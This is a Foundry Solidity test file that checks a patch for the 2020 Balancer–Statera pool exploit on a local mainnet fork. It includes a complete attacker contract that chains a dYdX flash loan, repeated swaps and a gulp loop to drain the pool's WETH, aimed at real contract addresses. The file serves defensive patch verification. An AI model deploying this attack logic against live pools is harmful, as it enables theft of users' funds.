// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.0;

import "forge-std/Test.sol";

// Patch verification for the Balancer x Statera (STA) exploit (June 2020).
//
// The fix (patch/fix.diff): BPool._pullUnderlying() measures the pool's token balance
// before and after transferFrom and requires the increase to equal the amount the
// records were credited with (ERR_ERC20_BAD_AMOUNT otherwise). STA burns 1% on every
// transfer, so the pool can no longer book more STA than it really holds.
// The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/BPool.sol) compiled with the on-chain contract's exact compiler settings;
// it is built by crypto-training's scripts/build-poc-patch.mjs and is the same code
// the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2020-06-Balancer_20200628_exp --match-path test/Balancer_20200628_patch.sol -vv

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IBPool {
    function swapExactAmountIn(
        address tokenIn,
        uint256 tokenAmountIn,
        address tokenOut,
        uint256 minAmountOut,
        uint256 maxPrice
    ) external returns (uint256 tokenAmountOut, uint256 spotPriceAfter);
    function swapExactAmountOut(
        address tokenIn,
        uint256 maxAmountIn,
        address tokenOut,
        uint256 tokenAmountOut,
        uint256 maxPrice
    ) external returns (uint256 tokenAmountIn, uint256 spotPriceAfter);
    function rebind(address token, uint256 balance, uint256 denorm) external;
    function getController() external view returns (address);
    function getDenormalizedWeight(address token) external view returns (uint256);
    function gulp(address token) external;
    function getBalance(address token) external view returns (uint256);
}

struct AccountInfo {
    address owner;
    uint256 number;
}

library Types {
    enum AssetDenomination {
        Wei,
        Par
    }

    enum AssetReference {
        Delta,
        Target
    }

    struct AssetAmount {
        bool sign;
        AssetDenomination denomination;
        AssetReference ref;
        uint256 value;
    }
}

library Actions {
    enum ActionType {
        Deposit,
        Withdraw,
        Transfer,
        Buy,
        Sell,
        Trade,
        Liquidate,
        Vaporize,
        Call
    }

    struct ActionArgs {
        ActionType actionType;
        uint256 accountId;
        Types.AssetAmount amount;
        uint256 primaryMarketId;
        uint256 secondaryMarketId;
        address otherAddress;
        uint256 otherAccountId;
        bytes data;
    }
}

interface ISoloMargin {
    function operate(AccountInfo[] memory accounts, Actions.ActionArgs[] memory actions) external;
}

address constant DYDX = 0x1E0447b19BB6EcFdAe1e4AE1694b0C3659614e4e;
address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
address constant STA = 0xa7DE087329BFcda5639247F96140f9DAbe3DeED1;
IBPool constant BPOOL = IBPool(0x0e511Aa1a137AaD267dfe3a6bFCa0b856C1a3682);

/// The DeFiHackLabs attack from test/Balancer_20200628_exp.sol (same flash loan, same
/// swap ladder, same swapExactAmountOut + 20x "sell 1 wei + gulp" drain), moved into its
/// own contract so it can run against both versions.
contract BalancerAttacker {
    uint256 public constant BONE = 10 ** 18;
    uint256 public constant MAX_IN_RATIO = BONE / 2;

    function run() external {
        IERC20Min(WETH).approve(DYDX, type(uint256).max);
        IERC20Min(WETH).approve(address(BPOOL), type(uint256).max);
        IERC20Min(STA).approve(address(BPOOL), type(uint256).max);

        AccountInfo[] memory accounts = new AccountInfo[](1);
        accounts[0].owner = address(this);
        accounts[0].number = 1;

        Actions.ActionArgs[] memory actions = new Actions.ActionArgs[](3);
        uint256 wethAmount = IERC20Min(WETH).balanceOf(DYDX);
        actions[0].actionType = Actions.ActionType.Withdraw;
        actions[0].amount.value = wethAmount;
        actions[0].otherAddress = address(this);

        actions[1].actionType = Actions.ActionType.Call;
        actions[1].otherAddress = address(this);

        actions[2].actionType = Actions.ActionType.Deposit;
        actions[2].amount.sign = true;
        actions[2].amount.value = wethAmount + 2;
        actions[2].otherAddress = address(this);

        ISoloMargin(DYDX).operate(accounts, actions);
    }

    function bmul(uint256 a, uint256 b) internal pure returns (uint256) {
        return (a * b + (BONE / 2)) / BONE;
    }

    function callFunction(address, AccountInfo memory, bytes memory) external {
        BPOOL.gulp(WETH);
        uint256 MaxinRatio = bmul(BPOOL.getBalance(WETH), MAX_IN_RATIO);
        BPOOL.swapExactAmountIn(WETH, MaxinRatio - 1e18, STA, 0, 9999 * 1e18);
        BPOOL.swapExactAmountIn(STA, IERC20Min(STA).balanceOf(address(this)), WETH, 0, 9999 * 1e18);
        MaxinRatio = bmul(BPOOL.getBalance(WETH), MAX_IN_RATIO);
        BPOOL.swapExactAmountIn(WETH, (MaxinRatio * 50) / 100, STA, 0, 9999 * 1e18);
        BPOOL.swapExactAmountIn(STA, IERC20Min(STA).balanceOf(address(this)), WETH, 0, 9999 * 1e18);
        MaxinRatio = bmul(BPOOL.getBalance(WETH), MAX_IN_RATIO);
        BPOOL.swapExactAmountIn(WETH, (MaxinRatio * 25) / 100, STA, 0, 9999 * 1e18);
        BPOOL.swapExactAmountIn(STA, IERC20Min(STA).balanceOf(address(this)), WETH, 0, 9999 * 1e18);

        for (uint256 i = 0; i < 16; i++) {
            MaxinRatio = bmul(BPOOL.getBalance(WETH), MAX_IN_RATIO);
            if ((i + 1) < 9) {
                BPOOL.swapExactAmountIn(WETH, (MaxinRatio * (i + 1) * 10) / 100, STA, 0, 9999 * 1e18);
            } else {
                BPOOL.swapExactAmountIn(WETH, (MaxinRatio * 95) / 100, STA, 0, 9999 * 1e18);
            }
        }

        require(IERC20Min(STA).balanceOf(address(this)) > 0, "swap weth to sta failed");

        BPOOL.swapExactAmountOut(
            WETH, 99_999_999_999 * 1e18, STA, IERC20Min(STA).balanceOf(address(BPOOL)) - 1, 99_999 * 1e18
        );
        BPOOL.gulp(STA);

        for (uint256 j = 0; j < 20; j++) {
            BPOOL.swapExactAmountIn(STA, 1, WETH, 0, 9999 * 1e18);
            BPOOL.gulp(STA);
        }
    }
}

contract BalancerPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x0e511aa1a137aad267dfe3a6bfca0b856c1a3682.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 10_355_806);
        vm.label(address(BPOOL), "BPool");
        vm.label(STA, "STA");
        vm.label(WETH, "WETH");
        vm.label(DYDX, "SoloMargin");
    }

    function _applyPatch() internal {
        vm.etch(address(BPOOL), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original BPool the attack drains the pool's WETH side.
    function test_vulnerable_poolWethDrained() public {
        uint256 poolWethBefore = IERC20Min(WETH).balanceOf(address(BPOOL));
        BalancerAttacker attacker = new BalancerAttacker();
        attacker.run();
        uint256 profit = IERC20Min(WETH).balanceOf(address(attacker));
        uint256 poolWethAfter = IERC20Min(WETH).balanceOf(address(BPOOL));
        emit log_named_decimal_uint("vulnerable: pool WETH before", poolWethBefore, 18);
        emit log_named_decimal_uint("vulnerable: pool WETH after", poolWethAfter, 18);
        emit log_named_decimal_uint("vulnerable: attacker WETH profit", profit, 18);
        assertGt(profit, 455 ether, "vulnerable pool should be drained");
        assertLt(poolWethAfter, 1 ether, "pool's WETH side should be gone");
    }

    /// The patched BPool: the same attack reverts at the first STA sale and nothing moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 poolWethBefore = IERC20Min(WETH).balanceOf(address(BPOOL));
        uint256 poolStaBefore = IERC20Min(STA).balanceOf(address(BPOOL));
        uint256 recordStaBefore = BPOOL.getBalance(STA);
        BalancerAttacker attacker = new BalancerAttacker();

        vm.expectRevert(bytes("ERR_ERC20_BAD_AMOUNT"));
        attacker.run();

        emit log_named_decimal_uint("patched: pool WETH before", poolWethBefore, 18);
        emit log_named_decimal_uint("patched: pool WETH after", IERC20Min(WETH).balanceOf(address(BPOOL)), 18);
        emit log_named_decimal_uint("patched: attacker WETH", IERC20Min(WETH).balanceOf(address(attacker)), 18);
        assertEq(IERC20Min(WETH).balanceOf(address(attacker)), 0, "attacker gains nothing");
        assertEq(IERC20Min(WETH).balanceOf(address(BPOOL)), poolWethBefore, "pool keeps its WETH");
        assertEq(IERC20Min(STA).balanceOf(address(BPOOL)), poolStaBefore, "pool keeps its STA");
        assertEq(BPOOL.getBalance(STA), recordStaBefore, "STA record unchanged");
    }

    /// Where the fix bites: the attacker's first STA sale. The pool books the full amount
    /// but STA delivers 99%, so the pull reverts. (The WETH->STA buy before it succeeds.)
    function test_patched_staSaleShortfallRejected() public {
        _applyPatch();
        address trader = makeAddr("trader");
        deal(WETH, trader, 10 ether);
        vm.startPrank(trader);
        IERC20Min(WETH).approve(address(BPOOL), type(uint256).max);
        IERC20Min(STA).approve(address(BPOOL), type(uint256).max);
        BPOOL.swapExactAmountIn(WETH, 10 ether, STA, 0, type(uint256).max);
        uint256 sta = IERC20Min(STA).balanceOf(trader);
        emit log_named_decimal_uint("patched: STA received for 10 WETH", sta, 18);
        vm.expectRevert(bytes("ERR_ERC20_BAD_AMOUNT"));
        BPOOL.swapExactAmountIn(STA, sta, WETH, 0, type(uint256).max);
        vm.stopPrank();
    }

    /// The patch keeps the pool working for standard tokens: a WETH->STA swap and the
    /// controller adding WETH liquidity (rebind pulls tokens through the same
    /// _pullUnderlying) both go through, and the WETH record stays equal to the real
    /// balance. A WETH donation is still absorbed by gulp().
    function test_patched_wethSwapRebindAndGulpStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address controller = BPOOL.getController();
        deal(WETH, alice, 20 ether);
        deal(WETH, controller, 10 ether);

        BPOOL.gulp(WETH); // start from record == real balance
        uint256 recordBefore = BPOOL.getBalance(WETH);

        vm.startPrank(alice);
        IERC20Min(WETH).approve(address(BPOOL), type(uint256).max);
        (uint256 staOut,) = BPOOL.swapExactAmountIn(WETH, 10 ether, STA, 0, type(uint256).max);
        assertGt(staOut, 0, "swap pays out STA");
        assertGt(IERC20Min(STA).balanceOf(alice), 0, "alice holds STA");
        assertEq(BPOOL.getBalance(WETH), recordBefore + 10 ether, "WETH record credited");
        vm.stopPrank();

        vm.startPrank(controller);
        IERC20Min(WETH).approve(address(BPOOL), type(uint256).max);
        BPOOL.rebind(WETH, recordBefore + 20 ether, BPOOL.getDenormalizedWeight(WETH));
        vm.stopPrank();
        assertEq(BPOOL.getBalance(WETH), recordBefore + 20 ether, "rebind credited the liquidity");
        assertEq(BPOOL.getBalance(WETH), IERC20Min(WETH).balanceOf(address(BPOOL)), "WETH record == balance");

        vm.prank(alice);
        IERC20Min(WETH).transfer(address(BPOOL), 10 ether); // a plain donation
        BPOOL.gulp(WETH);
        assertEq(BPOOL.getBalance(WETH), recordBefore + 30 ether, "gulp absorbs the donation");
        emit log_named_decimal_uint("patched: STA out for 10 WETH", staOut, 18);
        emit log_named_decimal_uint("patched: pool WETH record after swap+rebind+gulp", BPOOL.getBalance(WETH), 18);
    }
}
